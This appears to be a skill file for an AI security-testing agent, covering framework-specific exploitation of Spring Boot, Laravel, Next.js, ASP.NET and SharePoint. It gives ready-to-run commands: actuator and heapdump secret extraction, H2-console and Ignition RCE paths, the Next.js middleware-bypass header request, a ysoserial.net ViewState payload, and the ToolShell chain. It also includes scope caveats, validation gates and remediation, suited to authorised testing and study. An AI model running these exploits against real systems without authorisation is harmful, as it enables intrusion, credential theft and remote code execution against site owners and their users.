---
name: web-framework-bugs
description: >-
  Exploit framework-specific attack surfaces that don't fit the generic
  vulnerability-class skills — the per-framework endpoints, defaults, and
  version-gated bugs reached only after fingerprinting the stack. Covers Spring
  Boot (Actuator /env & /heapdump secret extraction, H2-console RCE, SpEL,
  Spring4Shell CVE-2022-22965), Laravel (debug/Whoops + Ignition RCE
  CVE-2021-3129, Telescope/Horizon, APP_KEY cookie forgery), Next.js
  (/_next/image SSRF, Server Actions auth/SSRF, middleware bypass CVE-2025-29927
  via x-middleware-subrequest, /_next/data IDOR, debug endpoints), and
  ASP.NET/IIS (ViewState deserialization, machineKey to ysoserial.net RCE,
  trace.axd/elmah.axd, WCF .svc) including the on-prem SharePoint ToolShell
  chain (CVE-2025-53770). Each technique states affected versions,
  prerequisites, detection, and validation. Use when recon fingerprints Spring
  Boot, Laravel, Next.js, ASP.NET, or SharePoint; generic
  injection/SSRF/deserialization mechanics live in the web-* class skills.
  Follows methodology.
---

# Web Framework-Specific Bugs

Once `recon` fingerprints the stack, each framework has its own high-value,
version-gated surface that the generic class skills don't name. Run `methodology`
first. This skill owns the *framework-specific* play; the underlying mechanics
(SSTI, SSRF, deserialization, IDOR) are cross-referenced to the class skills.

> **Verify the version and prerequisites before claiming a CVE.** Many of these
> are gated on a deploy mode, a debug flag, or a patch level — a matching product
> banner is not proof. Separate "historically vulnerable" from "exploitable here."

---

## Spring Boot / Spring (Java)

**Fingerprint:** Whitelabel Error Page, `X-Application-Context` header, Java stack
traces, `/actuator`. Check base paths `""`, `/actuator`, `/manage`, `/management`.

**Actuator exposure** — enumerate, but require actuator-shaped JSON (Spring returns
200 + a Whitelabel/login page for many paths — status alone is a false positive):
```bash
for ep in env heapdump threaddump mappings beans configprops loggers httptrace shutdown jolokia; do
  ct=$(curl -s -o /dev/null -w '%{content_type}' -H 'Accept: application/json' "$B/actuator/$ep")
  echo "$ct" | grep -qi json && echo "[+] $ep"
done
```
- **`/actuator/heapdump`** → download the `.hprof` and `strings | grep -iE
  'password|secret|AKIA|Bearer|_key'` → plaintext creds/tokens from memory
  (Critical). **`/actuator/env`** → secrets in properties (High). `/actuator/shutdown`
  (POST) = availability. `jolokia` → read MBean system properties / potential RCE.
- **H2 console** (`/h2-console`, default `sa`/empty) → `CREATE ALIAS ... Runtime.exec`
  → RCE (Critical) when the in-memory DB console is exposed.

**SpEL injection** → `#{7*7}`/`${7*7}` reflecting `49` in a user-controlled field
(email templates, `@Value`). `exec()` returns a Process (no visible output) — confirm
RCE via an **OOB** `curl` callback. (Template-engine mechanics → `web-injection`.)

**Spring4Shell (CVE-2022-22965)** — **prerequisites matter:** Spring Framework
`< 5.3.18`/`< 5.2.20`, **JDK 9+**, **deployed as a WAR on Tomcat**. The default
Spring Boot *embedded-jar* deployment is **not** vulnerable. Detect with a benign
`class.module.classLoader.*` binding and an OOB callback before any webshell write.

**Spring Cloud Function SpEL (CVE-2022-22963)** — `spring.cloud.function.routing-expression`
request header → SpEL RCE on affected `spring-cloud-function` (≤3.1.6/3.2.2).

## Laravel (PHP)

**Fingerprint:** `laravel_session` cookie, `Whoops`/Ignition error page on a forced
404, `/storage/` paths, `csrf-token` meta.

**Ignition RCE (CVE-2021-3129)** — **prerequisites:** `APP_DEBUG=true` (Whoops
visible) + `facade/ignition < 2.5.2` (Laravel `< 8.4.2`) + writable
`storage/logs`. Path: `POST /_ignition/execute-solution` with
`MakeViewVariableOptionalSolution` + a `php://filter` chain that poisons
`storage/logs/laravel.log` into a PHP payload (tool: `ambionics/laravel-ignition-rce`,
which builds the PHPGGC chain). Confirm with `id`/OOB, not just a 200 from
`/_ignition/health-check`.
```bash
curl -s "$T/_ignition/health-check"   # endpoint present?
curl -s "$T/nonexistent" | grep -i 'Whoops\|Ignition'   # debug on?
```
**Telescope `/telescope` / Horizon `/horizon`** — if unauthenticated, expose
request/DB/redis logs, env, and failed-job payloads (secrets/PII). **`APP_KEY` leak**
(.env/debug) → decrypt/forge Laravel encrypted cookies → session forgery → ATO
(→ `web-auth-access-control`). Also mass assignment via Eloquent `$fillable`
(→ `api-auth-authorization`).

## Next.js (React SSR)

**Fingerprint:** `x-powered-by: Next.js`, `__NEXT_DATA__`, `/_next/static/`; get the
build id: `curl -s $T/ | grep -oP '"buildId":"\K[^"]+'`.

- **Middleware bypass (CVE-2025-29927)** — sending the internal
  `x-middleware-subrequest` header makes Next.js **skip middleware** (which often
  enforces auth). Affected `11.1.4`–`13.5.6`, `14.x < 14.2.25`, `15.x < 15.2.3`
  (fixed 14.2.25 / 15.2.3, backports 12.3.5 / 13.5.9). The header value is the
  middleware path repeated up to the recursion depth, e.g. `middleware` ×5 (or
  `src/middleware`; pages-router `pages/_middleware`). Test a protected route with
  and without the header:
  ```bash
  curl -s -o /dev/null -w '%{http_code}' $T/admin
  curl -s -o /dev/null -w '%{http_code}' $T/admin \
    -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
  ```
- **`/_next/image` SSRF** — `?url=` fetch. **False-positive guard:** the optimizer
  only fetches hosts allowed by `images.remotePatterns`; a non-allowed `url` returns
  **400** (normal rejection, not a bypass), and a **200** returns an *optimized
  image*, not the upstream body — **status code never confirms SSRF.** Confirm only
  via an **OOB callback to a unique Collaborator subdomain** (SSRF mechanics →
  `web-server-side`).
- **Server Actions** — enforce auth server-side? Call the action id (`Next-Action`
  header) directly without a session (auth bypass). CVE-2024-34351 is a *Server
  Actions* SSRF via a `Host`-trusting relative redirect (13.4.0–<14.1.1), not an
  image bug.
- **`/_next/data/<buildId>/…json` IDOR** — middleware may not apply; enumerate other
  users' server-side props (→ `web-auth-access-control`). **Debug endpoints**
  (`__nextjs_original-stack-frame`, `__nextjs_launch-editor`) exist **only under
  `next dev`** — a 404 in production is expected; treat only a non-404 as the finding.

## ASP.NET / IIS (and SharePoint)

**Fingerprint:** `X-AspNet-Version` (classic .NET Framework only), `Server:
Microsoft-IIS`, `ASP.NET_SessionId`/`.ASPXAUTH` cookies, `__VIEWSTATE` in forms.

**ViewState deserialization → RCE** — the key signal is `__VIEWSTATEENCRYPTED`
value **empty** = ViewState is *signed-only, not encrypted* → forging needs only the
`<machineKey>` validation key. With a **known/leaked/default machineKey**:
```bash
# build a ViewState deserialization payload:
ysoserial.net -p ViewState -g TypeConfuseDelegate -c "cmd" \
  --generator=<__VIEWSTATEGENERATOR> --validationkey=<KEY> --validationalg=<ALG>
```
machineKey recovery sources: `web.config` leak (LFI/`.git`), decompiled/sample keys,
or Telerik key leaks. Trigger a 500 via a stale ViewState POST to read the exact
`.NET Framework Version` banner. (Deserialization mechanics → `web-server-side`.)

**Low/Medium disclosure tier (still reportable):** `trace.axd` / `elmah.axd` anonymous
(leaks every request/error + stack traces — High if anonymous); `customErrors
mode="Off"` stack traces; WCF `/*.svc?wsdl` / `?mex` exposing admin contracts.

**SharePoint ToolShell (CVE-2025-53770/53771, on-prem)** — a current (2025) ViewState
RCE chain on SharePoint 2016/2019/Subscription Edition (and unpatched 2013). Signals:
`SPRequestGuid`/`MicrosoftSharePointTeamServices` headers, `/_layouts/15/` paths.
Precondition chain: anonymous `GET /_layouts/15/ToolPane.aspx?DisplayMode=Edit`
returns a page carrying `__REQUESTDIGEST` (also mintable anonymously at
`POST /_api/contextinfo`) **and** `__VIEWSTATEENCRYPTED=""` → feed a ViewState
deser payload. Enterprise/on-prem surface — confirm it's in WebApp scope for the
program before testing, and never run destructive commands.

---

## Validation gates

| Finding | Proof |
|---|---|
| Actuator heapdump | real credential extracted from the `.hprof` (and it authenticates) |
| SpEL / H2 / Spring4Shell | command output or OOB callback — not just a reflected `49` or a 200 |
| Ignition RCE | `id`/OOB from `/_ignition/execute-solution`, with debug mode confirmed on |
| Next.js middleware bypass | protected route returns 200 **only** with the header |
| Next.js image SSRF | OOB callback to a unique Collaborator subdomain |
| ViewState / ToolShell | command execution via a forged ViewState (key confirmed) |

## Remediation (concise)

Disable/secure Actuator (`management.endpoints.web.exposure` minimal, auth-gated),
never expose `/heapdump` or H2 console in prod; patch Spring to ≥5.3.18 and avoid
WAR-on-Tomcat data-binding exposure; set `APP_DEBUG=false` and patch
`facade/ignition`, gate Telescope/Horizon; upgrade Next.js to the fixed release and
don't trust `x-middleware-subrequest`, lock `images.remotePatterns`; encrypt
ViewState + rotate/protect `machineKey`, disable `trace.axd`/`elmah.axd`, patch
SharePoint and apply AMSI/ASP.NET machineKey rotation.

## Handoffs

- SSTI/SSRF/deserialization/upload *mechanics* → `web-injection` / `web-server-side`.
- IDOR / session-forgery / machineKey→cookie impact → `web-auth-access-control`.
- Stack fingerprinting and spec/endpoint discovery → `recon`.
- Verify-or-kill, OOB gate → `methodology`. Write-up → `reporting`.
